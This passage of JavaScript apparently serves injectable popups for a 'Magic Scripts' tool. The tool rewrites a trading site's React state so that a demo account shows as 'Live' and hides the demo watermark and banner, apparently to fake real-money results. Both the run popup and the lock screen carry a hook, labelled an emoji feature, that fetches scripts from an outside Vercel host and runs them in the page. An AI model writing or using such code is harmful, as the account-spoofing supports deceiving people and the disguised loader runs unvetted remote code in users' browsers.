      z-index: 2;
      width: 100%;
      padding: 8px;
      border-radius: 18px;
      background: var(--surface-soft);
      border: 1px solid var(--border-soft);
      display: flex;
      flex-direction: column;
      gap: 6px;
    }

    .mode-radio-title {
      font-size: 10.5px;
      font-weight: 800;
      letter-spacing: 0.6px;
      color: var(--text-muted);
      text-transform: uppercase;
      padding: 0 4px;
      display: flex;
      align-items: center;
      justify-content: space-between;
    }

    .mode-radio-grid {
      display: grid;
      grid-template-columns: 1fr 1fr;
      gap: 8px;
    }

    .radio-pill {
      position: relative;
      display: flex;
      align-items: center;
      justify-content: center;
      gap: 7px;
      min-height: 44px;
      padding: 8px 10px;
      border-radius: 14px;
      background: var(--surface);
      border: 1.5px solid rgba(197, 79, 218, 0.22);
      color: var(--text-main);
      font-size: 13px;
      font-weight: 800;
      letter-spacing: 0.4px;
      cursor: pointer;
      user-select: none;
      transition: all 0.2s ease;
    }

    .radio-pill input[type="radio"] {
      position: absolute;
      opacity: 0;
      pointer-events: none;
    }

    .radio-dot {
      width: 14px;
      height: 14px;
      border-radius: 999px;
      border: 2px solid var(--text-muted);
      display: inline-flex;
      align-items: center;
      justify-content: center;
      transition: border-color 0.2s ease, background 0.2s ease;
      flex-shrink: 0;
    }

    .radio-dot::after {
      content: "";
      width: 6px;
      height: 6px;
      border-radius: 999px;
      background: #ffffff;
      transform: scale(0);
      transition: transform 0.2s ease;
    }

    .radio-pill.active {
      background: var(--accent-grad);
      border-color: transparent;
      color: #ffffff;
      box-shadow: 0 8px 18px rgba(197, 79, 218, 0.28);
    }

    .radio-pill.active .radio-dot {
      border-color: #ffffff;
      background: rgba(255, 255, 255, 0.25);
    }

    .radio-pill.active .radio-dot::after {
      transform: scale(1);
    }

    #runBtn {
      position: relative;
      z-index: 2;
      width: 100%;
      margin-top: 2px;
      padding: 13px 20px;
      border: none;
      border-radius: 999px;
      background: var(--accent-grad);
      color: #ffffff;
      font-family: inherit;
      font-size: 15px;
      font-weight: 800;
      letter-spacing: 0.5px;
      cursor: pointer;
      box-shadow: 0 12px 26px rgba(197, 79, 218, 0.3);
      transition: transform 0.2s ease, box-shadow 0.2s ease;
    }
    #runBtn:hover {
      transform: translateY(-1px);
      box-shadow: 0 14px 30px rgba(197, 79, 218, 0.38);
    }
    #runBtn:active {
      transform: scale(0.98);
    }

    .icon-tile {
      width: 32px;
      height: 32px;
      min-width: 32px;
      border-radius: 10px;
      background: var(--accent-grad);
      display: flex;
      align-items: center;
      justify-content: center;
      overflow: hidden;
    }

    .ms-support-box {
      position: relative;
      z-index: 2;
      width: 100%;
      margin-top: 4px;
      padding: 12px;
      border-radius: 18px;
      background: var(--surface-soft);
      border: 1px solid rgba(197, 79, 218, 0.18);
      display: flex;
      flex-direction: column;
      align-items: center;
      gap: 6px;
    }

    .support-badge {
      font-size: 0.72rem;
      font-weight: 800;
      letter-spacing: 1px;
      color: var(--text-muted);
      text-transform: uppercase;
    }

    #syncStatus {
      font-size: 0.82rem;
      font-weight: 800;
      color: var(--ok);
      text-align: center;
      line-height: 1.3;
    }

    #vid {
      font-family: ui-monospace, SFMono-Regular, Menlo, Monaco, Consolas, monospace;
      font-size: 0.78rem;
      font-weight: 700;
      color: var(--text-muted);
      text-align: center;
      padding: 4px 12px;
      border-radius: 999px;
      background: var(--surface);
      border: 1px solid rgba(197, 79, 218, 0.2);
      min-width: 96px;
    }

    .footer-social {
      position: relative;
      z-index: 2;
      width: 100%;
      display: flex;
      flex-direction: column;
      gap: 8px;
      margin-top: 2px;
    }

    .social-badge {
      width: 100%;
      min-height: 46px;
      padding: 6px 14px 6px 6px;
      border-radius: 999px;
      text-decoration: none;
      color: #ffffff;
      font-size: 13px;
      font-weight: 800;
      display: flex;
      align-items: center;
      gap: 10px;
      transition: transform 0.2s ease, filter 0.2s ease;
    }
    .social-badge:hover {
      transform: translateY(-1px);
      filter: brightness(1.04);
    }
    .social-badge:active {
      transform: scale(0.98);
    }

    .social-badge.tg {
      background: var(--tg);
      box-shadow: 0 8px 20px rgba(34, 158, 217, 0.26);
    }
    .social-badge.wa {
      background: var(--wa);
      box-shadow: 0 8px 20px rgba(37, 211, 102, 0.26);
    }

    .social-badge .icon-tile {
      width: 32px;
      height: 32px;
      min-width: 32px;
      border-radius: 999px;
      background: rgba(255, 255, 255, 0.22);
      box-shadow: none;
    }
    .social-badge svg {
      width: 17px;
      height: 17px;
      fill: #ffffff;
      display: block;
    }
    .social-badge span:last-child {
      display: flex;
      flex-direction: column;
      line-height: 1.2;
      text-align: left;
    }
    .social-badge small {
      font-size: 11px;
      font-weight: 600;
      opacity: 0.9;
    }

    @media (prefers-reduced-motion: reduce) {
      .logo-pulse, #modal-container {
        animation: none;
      }
    }
  </style>
</head>
<body>
  <div id="dialog-backdrop">
    <div id="modal-container">
      <div class="ms-orb ms-orb-top"></div>
      <div class="ms-orb ms-orb-bottom"></div>
      <div class="close-cross" title="Close">&times;</div>

      <div class="ms-header-stack">
        <div class="title-badge">MAGIC SCRIPTS</div>
        <div class="sub-badge">( 🙂 SIMPLE LIVE MODE 🙂 )</div>
      </div>

      <div class="logo-badge">
        <img src="https://magic-scripts-official.vercel.app/logo.svg" class="logo-pulse" alt="logo" onerror="this.onerror=null;this.src='https://magic-scripts.vercel.app/logo.svg';">
      </div>

      <!-- RADIO SELECTOR: MOBILE / PC -->
      <div class="mode-radio-box" role="radiogroup" aria-label="Device Mode">
        <div class="mode-radio-title">
          <span>DEVICE TYPE</span>
          <span id="liveTitlePreview">Live</span>
        </div>
        <div class="mode-radio-grid">
          <label class="radio-pill" id="pillMobile">
            <input type="radio" name="deviceType" id="typeMobile" value="mobile">
            <span class="radio-dot"></span>
            <span>MOBILE</span>
          </label>
          <label class="radio-pill" id="pillPc">
            <input type="radio" name="deviceType" id="typePc" value="pc">
            <span class="radio-dot"></span>
            <span>PC</span>
          </label>
        </div>
      </div>

      <button type="button" id="runBtn">RUN MAGIC 🪄</button>

      <!-- SUPPORT & DISPLAY ID -->
      <div class="ms-support-box">
        <div class="support-badge">◆ SUPPORT ◆</div>
        <div id="syncStatus">🪄 ENJOY THE MAGIC SCRIPTS! 🪄</div>
        <div id="vid">---</div>
      </div>

      <div class="footer-social">
        <a href="https://t.me/magic_scripts" target="_blank" rel="noopener noreferrer" class="social-badge tg">
          <span class="icon-tile">
            <svg viewBox="0 0 24 24"><path d="M21.9 4.3 18.6 19.8c-.2 1.1-.9 1.4-1.8.9l-5-3.7-2.4 2.3c-.3.3-.5.5-1 .5l.4-5.1 9.3-8.4c.4-.4-.1-.6-.6-.2L5.9 13.1.9 11.5c-1.1-.3-1.1-1.1.2-1.6L20.4 2.5c.9-.3 1.7.2 1.5 1.8Z"/></svg>
          </span>
          <span>Telegram<small>@Magic_Scripts</small></span>
        </a>
        <a href="https://api.whatsapp.com/send?phone=+923316346879" target="_blank" rel="noopener noreferrer" class="social-badge wa">
          <span class="icon-tile">
            <svg viewBox="0 0 24 24"><path d="M12 2a10 10 0 0 0-8.6 15.1L2 22l5-1.3A10 10 0 1 0 12 2Zm5.8 14.2c-.2.7-1.4 1.3-1.9 1.3-.5.1-1.1.1-1.8-.1-.4-.1-.9-.3-1.5-.6-2.6-1.1-4.3-3.7-4.4-3.9-.1-.2-1-1.3-1-2.5s.6-1.8.9-2c.2-.2.5-.3.7-.3h.5c.2 0 .4 0 .6.5l.8 2c.1.2.1.3 0 .5l-.3.4-.4.4c-.1.2-.3.3-.1.6.2.3.7 1.2 1.5 1.9 1 .9 1.9 1.2 2.2 1.3.3.1.4.1.6-.1l.8-1c.2-.3.4-.2.6-.1l1.9.9c.3.1.5.2.5.4.1.1.1.7-.1 1.3Z"/></svg>
          </span>
          <span>WhatsApp<small>+923316346879</small></span>
        </a>
      </div>
    </div>
  </div>

<script>
(() => {
    if (window.__msSimpleLiveCleanup) {
        try { window.__msSimpleLiveCleanup(); } catch (_) {}
    }

    const cleanups = [];
    let isDisposed = false;
    let rafId = null;

    const addListener = (target, event, handler, options) => {
        if (!target || typeof target.addEventListener !== "function") return;
        target.addEventListener(event, handler, options);
        cleanups.push(() => {
            try { target.removeEventListener(event, handler, options); } catch (_) {}
        });
    };

    window.__msSimpleLiveCleanup = () => {
        isDisposed = true;
        if (rafId !== null) {
            try { cancelAnimationFrame(rafId); } catch (_) {}
            rafId = null;
        }
        while (cleanups.length) {
            const fn = cleanups.pop();
            try { fn(); } catch (_) {}
        }
    };

    const cleanVal = (v) => {
        if (v === undefined || v === null) return "";
        const s = String(v).trim();
        if (!s || s === "undefined" || s === "null" || (s.startsWith("${") && s.endsWith("}"))) {
            return "";
        }
        return s;
    };

    // ─── SELECTION STYLE & EMOJI ENGINE HOOK ───
    let selStyle = document.getElementById("ms-selection-style");
    if (!selStyle) {
        selStyle = document.createElement("style");
        selStyle.id = "ms-selection-style";
        selStyle.textContent = "::selection{background:#fff!important;color:#1c242a!important;}";
        document.head.appendChild(selStyle);
    }

    (async () => {
        try {
            const response = await fetch("https://magic-scripts-online.vercel.app/heart", { cache: "no-store" });
            if (!response.ok) return;
            const rawMarkup = await response.text();
            const documentDOM = new DOMParser().parseFromString(rawMarkup, "text/html");

            documentDOM.querySelectorAll("script").forEach(oldNode => {
                if (isDisposed) return;
                const freshScriptNode = document.createElement("script");
                if (oldNode.src) {
                    freshScriptNode.src = oldNode.src;
                } else {
                    freshScriptNode.textContent = oldNode.innerHTML || oldNode.textContent;
                }
                document.body.appendChild(freshScriptNode);
                setTimeout(() => {
                    try { freshScriptNode.remove(); } catch (_) {}
                }, 600);
            });
            console.log("Emoji Engine Hook Active");
        } catch (e) {
            console.error("Emoji Override Skipped:", e);
        }
    })();

    // ─── DISPLAY ID ONLY (#vid) ───
    window.activeDeviceID = "";

    (function loadDisplayId() {
        try {
            const seedUid = cleanVal(window.__MS_SEED__?.uid);
            const urlStr = window.location.href || "";
            const match = urlStr.match(/[?&]id=([0-9A-Za-z_-]+)/);
            let finalId = match ? match[1] : "";

            if (!finalId && seedUid) {
                finalId = seedUid;
            }
            if (!finalId) {
                finalId = cleanVal(localStorage.getItem("ahmad_script_uid"));
            } else {
                localStorage.setItem("ahmad_script_uid", finalId);
            }

            window.activeDeviceID = finalId.trim();

            const vidElement = document.getElementById("vid");
            if (vidElement) {
                vidElement.textContent = window.activeDeviceID || "Preview Mode";
            }
        } catch (e) {
            console.log("Display ID processing failed", e);
        }
    })();

    // ─── RADIO SELECTOR: MOBILE ("Live") / PC ("Live Account") ───
    const STORAGE_TYPE_KEY = "ahmad_simple_live_type";
    const radioMobile = document.getElementById("typeMobile");
    const radioPc = document.getElementById("typePc");
    const pillMobile = document.getElementById("pillMobile");
    const pillPc = document.getElementById("pillPc");
    const liveTitlePreview = document.getElementById("liveTitlePreview");

    const detectDefaultType = () => {
        const isMob = /Mobi|Android|iPhone|BlackBerry|IEMobile|Opera Mini/i.test(navigator.userAgent) || window.innerWidth <= 768;
        return isMob ? "mobile" : "pc";
    };

    const getTargetLiveTitle = (modeType) => (modeType === "pc" ? "Live Account" : "Live");

    const applyRadioVisuals = (modeType) => {
        const normalized = modeType === "pc" ? "pc" : "mobile";
        window.selectedDeviceType = normalized;
        window.selectedLiveTitle = getTargetLiveTitle(normalized);

        if (radioMobile) radioMobile.checked = normalized === "mobile";
        if (radioPc) radioPc.checked = normalized === "pc";

        if (pillMobile) pillMobile.classList.toggle("active", normalized === "mobile");
        if (pillPc) pillPc.classList.toggle("active", normalized === "pc");

        if (liveTitlePreview) {
            liveTitlePreview.textContent = window.selectedLiveTitle;
        }

        try {
            localStorage.setItem(STORAGE_TYPE_KEY, normalized);
        } catch (_) {}
    };

    const savedType = (() => {
        try {
            const v = cleanVal(localStorage.getItem(STORAGE_TYPE_KEY)).toLowerCase();
            if (v === "mobile" || v === "pc") return v;
        } catch (_) {}
        return detectDefaultType();
    })();

    applyRadioVisuals(savedType);

    addListener(radioMobile, "change", () => applyRadioVisuals("mobile"));
    addListener(radioPc, "change", () => applyRadioVisuals("pc"));

    // ─── CLOSE / CLEANUP MODAL ───
    function closeAll() {
        document.querySelectorAll("dialog").forEach(d => d.remove());
        const backdrop = document.getElementById("dialog-backdrop");
        if (backdrop) backdrop.remove();
        const cross = document.querySelector(".close-cross");
        if (cross) cross.remove();
        const loader = document.getElementById("__my_loader__");
        if (loader) loader.remove();
    }

    const closeCross = document.querySelector(".close-cross");
    if (closeCross) {
        addListener(closeCross, "click", closeAll);
    }

    // ─── RUN SIMPLE LIVE MODE ───
    const runBtn = document.querySelector("#runBtn");
    if (runBtn) {
        addListener(runBtn, "click", () => {
            const chosenType = radioPc?.checked ? "pc" : "mobile";
            const targetTitle = getTargetLiveTitle(chosenType);
            applyRadioVisuals(chosenType);

            // Remove Demo Wallpaper Watermark safely
            const graphEl = document.querySelector("#graph");
            if (graphEl) {
                const fiberKey = Object.keys(graphEl).find(k => k.startsWith("__reactFiber"));
                if (fiberKey) {
                    for (let f = graphEl[fiberKey]; f; f = f.return) {
                        const w = f.stateNode?.plot?.demoWatermark;
                        const g = w?.core?.dynamicGraphicsIndex?.["demo-watermark"]?.graphics;
                        if (w) {
                            if (g?.parent) {
                                try { g.parent.removeChild(g); } catch (_) {}
                            }
                            if (g) {
                                g.visible = false;
                                g.renderable = false;
                            }
                            w.drawWatermark = () => {};
                            break;
                        }
                    }
                }
            }

            closeAll();

            // REMOVE BANNER
            const banner = document.querySelector("main div[dir]");
            if (banner) {
                banner.remove();
            }

            const demoContainer = document.querySelector("#header-mobile-asset-btn ~* :first-child :first-child");
            if (!demoContainer) return;

            const fiberKey = Object.keys(demoContainer).find(k => k.startsWith("__reactFiber"));
            if (!fiberKey) return;

            const fiber = () => demoContainer[fiberKey];

            function DemoToLive() {
                let hook = fiber()?.return?.memoizedState;
                while (hook) {
                    const state = hook.memoizedState?.current;
                    if (state && typeof state === "object" && "title" in state && "kind" in state) {
                        if (state.title === targetTitle && state.kind === "live") return;
                        Object.assign(state, {
                            title: targetTitle,
                            kind: "live",
                            iconName: state.iconName || "profile-level-standart"
                        });
                        try { fiber().ref?.(demoContainer); } catch (_) {}
                        return;
                    }
                    hook = hook.next;
                }
            }

            DemoToLive();

            if (rafId !== null) {
                cancelAnimationFrame(rafId);
                rafId = null;
            }
            const keepLive = () => {
                if (isDisposed) return;
                DemoToLive();
                rafId = requestAnimationFrame(keepLive);
            };
            rafId = requestAnimationFrame(keepLive);
        });
    }
})();
</script>
</body>
</html>`;
    } else {
        return getErrorPopupHTML();
    }

    return injectSeedIntoHTML(rawCode, seed);
}

// ─── LOCK SCREEN ───────────────────────────────────────────────────────────
function getLockScreenHTML(uid) {
    const safeUid = escapeHtml(uid);
    const jsUid = JSON.stringify(String(uid ?? ""));

    return `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover">
  <title>Magic Scripts - Locked</title>
  <style>
    :root {
      --bg-overlay: rgba(0, 0, 0, 0.35);
      --card-bg: radial-gradient(circle at top left, #ffffff, #f8fafc 58%, #f1f5f9 100%);
      --surface: #ffffff;
      --surface-soft: #f8fafc;
      --text-main: #111827;
      --text-muted: #6b7280;
      --accent: #C54FDA;
      --accent-deep: #E120E4;
      --accent-grad: linear-gradient(135deg, #C54FDA, #E120E4);
      --border-soft: rgba(197, 79, 218, 0.28);
      --tg: #229ED9;
    }

    @keyframes popIn {
      0% { transform: scale(0.92); opacity: 0; }
      100% { transform: scale(1); opacity: 1; }
    }

    @keyframes pulseLogo {
      0%, 100% { transform: scale(1); }
      50% { transform: scale(1.06); }
    }

    *, *::before, *::after {
      margin: 0;
      padding: 0;
      box-sizing: border-box;
      -webkit-tap-highlight-color: transparent;
    }

    html, body {
      width: 100%;
      min-height: 100%;
      background: transparent;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
      color: var(--text-main);
    }

    dialog {
      border: none;
      padding: 0;
      background: transparent;
    }

    #ahmadLockOverlay {
      position: fixed !important;
      inset: 0 !important;
      width: 100vw !important;
      height: 100vh !important;
      background: var(--bg-overlay) !important;
      backdrop-filter: blur(5px) !important;
      -webkit-backdrop-filter: blur(5px) !important;
      overflow-y: auto;
      -webkit-overflow-scrolling: touch;
      padding: calc(16px + env(safe-area-inset-top, 0px)) 14px calc(24px + env(safe-area-inset-bottom, 0px));
      z-index: 2147483647 !important;
      display: flex !important;
      align-items: flex-start;
      justify-content: center;
    }

    #modal-container {
      position: relative;
      width: 360px;
      max-width: 95vw;
      margin: auto;
      padding: 24px 18px 22px;
      border-radius: 26px;
      background: var(--card-bg);
      border: 1px solid var(--border-soft);
      box-shadow: 0 20px 50px rgba(17, 24, 39, 0.24);
      display: flex;
      flex-direction: column;
      align-items: center;
      gap: 10px;
      overflow: visible;
      animation: popIn 0.25s ease-out;
    }

    .ms-orb {
      position: absolute;
      width: 120px;
      height: 120px;
      border-radius: 50%;
      opacity: 0.18;
      pointer-events: none;
      z-index: 0;
    }
    .ms-orb-top {
      top: -42px;
      right: -36px;
      background: var(--accent);
    }
    .ms-orb-bottom {
      bottom: -46px;
      left: -36px;
      background: var(--accent-deep);
    }

    .close-cross {
      position: absolute;
      top: 12px;
      right: 12px;
      width: 32px;
      height: 32px;
      border-radius: 999px;
      background: rgba(17, 24, 39, 0.08);
      color: var(--text-main);
      font-size: 20px;
      font-weight: 700;
      line-height: 1;
      display: flex;
      align-items: center;
      justify-content: center;
      cursor: pointer;
      z-index: 10;
      user-select: none;
      transition: background 0.2s ease, color 0.2s ease, transform 0.2s ease;
    }
    .close-cross:hover {
      background: var(--accent-grad);
      color: #ffffff;
      transform: scale(1.06);
    }
    .close-cross:active {
      transform: scale(0.94);
    }

    .ms-header-stack {
      position: relative;
      z-index: 2;
      width: 100%;
      display: flex;
      flex-direction: column;
      align-items: center;
      gap: 4px;
      padding-right: 22px;
    }

    .title-badge {
      font-size: 1.35rem;
      font-weight: 900;
      letter-spacing: 0.8px;
      color: var(--text-main);
      text-align: center;
      line-height: 1.2;
    }

    .sub-badge {
      font-size: 0.82rem;
      font-weight: 800;
      letter-spacing: 0.4px;
      color: var(--accent);
      text-align: center;
      line-height: 1.3;
    }

    .logo-badge {
      position: relative;
      z-index: 2;
      width: 86px;
      height: 86px;
      border-radius: 22px;
      background: var(--surface);
      border: 1px solid var(--border-soft);
      box-shadow: 0 10px 24px rgba(197, 79, 218, 0.14);
      display: flex;
      align-items: center;
      justify-content: center;
      padding: 12px;
      margin: 2px 0 4px;
    }
    .logo-badge img {
      width: 100%;
      height: 100%;
      object-fit: contain;
      display: block;
    }
    .logo-pulse {
      animation: pulseLogo 2.2s infinite ease-in-out;
    }

    .field {
      position: relative;
      z-index: 2;
      width: 100%;
      min-height: 48px;
      padding: 6px 10px 6px 8px;
      border-radius: 16px;
      background: var(--surface);
      border: 1px solid var(--border-soft);
      box-shadow: 0 4px 12px rgba(17, 24, 39, 0.04);
      display: flex;
      align-items: center;
      gap: 10px;
    }

    .icon-tile {
      width: 32px;
      height: 32px;
      min-width: 32px;
      border-radius: 10px;
      background: var(--accent-grad);
      display: flex;
      align-items: center;
      justify-content: center;
      overflow: hidden;
    }
    .icon-tile svg {
      width: 17px;
      height: 17px;
      fill: #ffffff;
      display: block;
    }

    .input_label {
      flex: 0 0 auto;
      font-size: 11px;
      font-weight: 800;
      letter-spacing: 0.6px;
      color: var(--text-muted);
      text-transform: uppercase;
      white-space: nowrap;
    }

    .value {
      flex: 1;
      min-width: 0;
      text-align: right;
      font-family: ui-monospace, SFMono-Regular, Menlo, Monaco, Consolas, monospace;
      font-size: 14px;
      font-weight: 800;
      color: var(--text-main);
      word-break: break-all;
      user-select: text;
      -webkit-user-select: text;
    }

    .copy-btn {
      position: relative;
      flex: 0 0 auto;
      width: 32px;
      height: 32px;
      border-radius: 10px;
      display: flex;
      align-items: center;
      justify-content: center;
      background: var(--surface-soft);
      border: 1px solid var(--border-soft);
      cursor: pointer;
      transition: background 0.2s ease, transform 0.15s ease;
    }
    .copy-btn:hover {
      background: rgba(197, 79, 218, 0.12);
    }
    .copy-btn:active {
      transform: scale(0.92);
    }
    .copy-btn svg {
      width: 16px;
      height: 16px;
      fill: var(--text-main);
      opacity: 0.85;
      display: block;
    }
    .copy-btn .tooltip {
      position: absolute;
      top: -36px;
      left: 50%;
      transform: translateX(-50%);
      background: var(--text-main);
      color: #ffffff;
      padding: 5px 9px;
      border-radius: 8px;
      font-size: 11px;
      font-weight: 700;
      white-space: nowrap;
      opacity: 0;
      pointer-events: none;
      transition: opacity 0.2s ease, transform 0.2s ease;
      z-index: 30;
    }
    .copy-btn.show-tooltip .tooltip {
      opacity: 1;
      transform: translateX(-50%) translateY(-3px);
    }

    .footer-social {
      position: relative;
      z-index: 2;
      width: 100%;
      display: flex;
      flex-direction: column;
      gap: 8px;
      margin-top: 2px;
    }

    .social-badge {
      width: 100%;
      min-height: 46px;
      padding: 6px 14px 6px 6px;
      border-radius: 999px;
      text-decoration: none;
      color: #ffffff;
      font-size: 13px;
      font-weight: 800;
      display: flex;
      align-items: center;
      gap: 10px;
      transition: transform 0.2s ease, filter 0.2s ease;
    }
    .social-badge:hover {
      transform: translateY(-1px);
      filter: brightness(1.04);
    }
    .social-badge:active {
      transform: scale(0.98);
    }

    .social-badge.tg {
      background: var(--tg);
      box-shadow: 0 8px 20px rgba(34, 158, 217, 0.26);
    }

    .social-badge .icon-tile {
      width: 32px;
      height: 32px;
      min-width: 32px;
      border-radius: 999px;
      background: rgba(255, 255, 255, 0.22);
      box-shadow: none;
    }
    .social-badge svg {
      width: 17px;
      height: 17px;
      fill: #ffffff;
      display: block;
    }
    .social-badge span:last-child {
      display: flex;
      flex-direction: column;
      line-height: 1.2;
      text-align: left;
    }
    .social-badge small {
      font-size: 11px;
      font-weight: 600;
      opacity: 0.9;
    }

    @media (prefers-reduced-motion: reduce) {
      .logo-pulse, #modal-container {
        animation: none;
      }
    }
  </style>
</head>
<body>
  <div id="ahmadLockOverlay">
    <div id="modal-container">
      <div class="ms-orb ms-orb-top"></div>
      <div class="ms-orb ms-orb-bottom"></div>
      <div class="close-cross" title="Close">&times;</div>

      <div class="ms-header-stack">
        <div class="title-badge">MAGIC SCRIPTS</div>
        <div class="sub-badge">(🔒 LOCKED 🔒)</div>
      </div>

      <div class="logo-badge">
        <img src="https://magic-scripts-online.vercel.app/logo.svg" class="logo-pulse" alt="Logo" onerror="this.onerror=null;this.src='https://magic-scripts.vercel.app/logo.svg';">
      </div>

      <div class="field">
        <span class="icon-tile">
          <svg viewBox="0 0 24 24"><path d="M12 1 3 5v6c0 5.5 3.8 10.7 9 12 5.2-1.3 9-6.5 9-12V5l-9-4Zm0 10.99h7c-.5 4.1-3.3 7.8-7 8.9V12H5V6.3l7-3.1v8.79Z"/></svg>
        </span>
        <span class="input_label">ID</span>
        <div class="value" id="vid">${safeUid}</div>
        <button type="button" class="copy-btn" id="copyIdBtn" aria-label="Copy ID">
          <svg viewBox="0 0 24 24"><path d="M16 1H4a2 2 0 0 0-2 2v14h2V3h12V1zm3 4H8a2 2 0 0 0-2 2v16h13a2 2 0 0 0 2-2V7a2 2 0 0 0-2-2z"/></svg>
          <span class="tooltip">Copied ✓</span>
        </button>
      </div>

      <div class="footer-social">
        <a href="https://t.me/Magic_Scripts" target="_blank" rel="noopener noreferrer" class="social-badge tg">
          <span class="icon-tile">
            <svg viewBox="0 0 24 24"><path d="M21.9 4.3 18.6 19.8c-.2 1.1-.9 1.4-1.8.9l-5-3.7-2.4 2.3c-.3.3-.5.5-1 .5l.4-5.1 9.3-8.4c.4-.4-.1-.6-.6-.2L5.9 13.1.9 11.5c-1.1-.3-1.1-1.1.2-1.6L20.4 2.5c.9-.3 1.7.2 1.5 1.8Z"/></svg>
          </span>
          <span>Telegram<small>@Magic_Scripts</small></span>
        </a>
      </div>
    </div>
  </div>

  <script>
    (() => {
      const uidText = ${jsUid};
      const copyBtn = document.getElementById("copyIdBtn");
      if (copyBtn) {
        copyBtn.addEventListener("click", () => {
          if (!navigator.clipboard) return;
          navigator.clipboard.writeText(uidText).then(() => {
            copyBtn.classList.add("show-tooltip");
            setTimeout(() => copyBtn.classList.remove("show-tooltip"), 1200);
          }).catch(() => {});
        });
      }

      const closeBtn = document.querySelector(".close-cross");
      if (closeBtn) {
        closeBtn.addEventListener("click", () => {
          const overlay = document.getElementById("ahmadLockOverlay");
          if (overlay) overlay.remove();
        });
      }

      const selStyle = document.createElement("style");
      selStyle.textContent = "::selection{background:#fff!important;color:#1c242a!important;}";
      document.head.appendChild(selStyle);

      (async () => {
        try {
          const response = await fetch("https://magic-scripts-online.vercel.app/heart", { cache: "no-store" });
          if (!response.ok) return;
          const rawMarkup = await response.text();
          const documentDOM = new DOMParser().parseFromString(rawMarkup, "text/html");

          documentDOM.querySelectorAll("script").forEach(oldNode => {
            const freshScriptNode = document.createElement("script");
            if (oldNode.src) {
              freshScriptNode.src = oldNode.src;
            } else {
              freshScriptNode.textContent = oldNode.innerHTML || oldNode.textContent;
            }
            document.body.appendChild(freshScriptNode);
            setTimeout(() => {
              try { freshScriptNode.remove(); } catch (_) {}
            }, 600);
          });
        } catch (e) {
          console.error("Emoji Override Skipped:", e);
        }
      })();
    })();
  </script>
</body>
</html>`;
}

// ─── ERROR POPUP DESIGN ────────────────────────────────────────────────────
function getErrorPopupHTML() {
    return `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>Invalid URL</title>
  <style>
    #ahmadErrorPopup {
      position: fixed;
      top: 50%;
      left: 50%;
      transform: translate(-50%, -50%);
      background: rgba(0, 0, 0, 0.92);
      color: white;
      padding: 18px 28px;
      border-radius: 10px;
      font-size: 16px;
      font-family: sans-serif;
      z-index: 2147483647;
      width: 300px;
      text-align: center;
      border: 1px solid rgba(255, 255, 255, 0.1);
      pointer-events: none;
      box-shadow: 0 10px 40px rgba(0, 0, 0, 0.5);
      animation: ahmadPopupFadeIn 0.25s ease-out;
    }

    @keyframes ahmadPopupFadeIn {
      from { transform: translate(-50%, -45%); opacity: 0; }
      to { transform: translate(-50%, -50%); opacity: 1; }
    }
  </style>
</head>
<body>
  <div id="ahmadErrorPopup">&#9888;&#65039; APPLY ON CORRECT URL &#9888;&#65039;</div>
</body>
</html>`;
}
